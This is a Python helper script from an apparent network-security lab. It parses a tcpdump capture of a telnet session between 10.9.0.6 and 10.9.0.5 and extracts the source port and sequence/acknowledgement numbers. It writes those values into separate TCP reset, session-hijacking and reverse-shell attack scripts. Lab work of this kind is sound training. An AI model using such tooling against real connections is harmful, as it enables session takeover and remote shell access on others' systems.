#!/usr/bin/env python3
import re, sys

task = int(sys.argv[1])

with open('/tmp/cap.txt') as f:
    lines = f.readlines()

sport = None
inject_seq = None
inject_ack = None

for line in lines:
    if sport is None:
        m = re.search(r'10\.9\.0\.6\.(\d+) > 10\.9\.0\.5\.23.*Flags \[S\]', line)
        if m:
            sport = m.group(1)
    m = re.search(r'10\.9\.0\.5\.23 > 10\.9\.0\.6\.\d+.* ack (\d+)', line)
    if m:
        inject_seq = m.group(1)
    m = re.search(r'10\.9\.0\.6\.\d+ > 10\.9\.0\.5\.23.* ack (\d+)', line)
    if m and m.group(1) != '1':
        inject_ack = m.group(1)

print(f"sport      = {sport}")
print(f"inject_seq = {inject_seq}")
print(f"inject_ack = {inject_ack}")

scripts = {2: '/volumes/rst_attack.py', 3: '/volumes/hijack.py', 4: '/volumes/reverse_shell.py'}
path = scripts[task]

with open(path) as f:
    content = f.read()

content = re.sub(r'sport=\d+', f'sport={sport}', content)
content = re.sub(r'seq=\d+', f'seq={inject_seq}', content)
if task in (3, 4):
    content = re.sub(r'ack=\d+', f'ack={inject_ack}', content)

with open(path, 'w') as f:
    f.write(content)

print(f"[OK] {path} atualizado!")
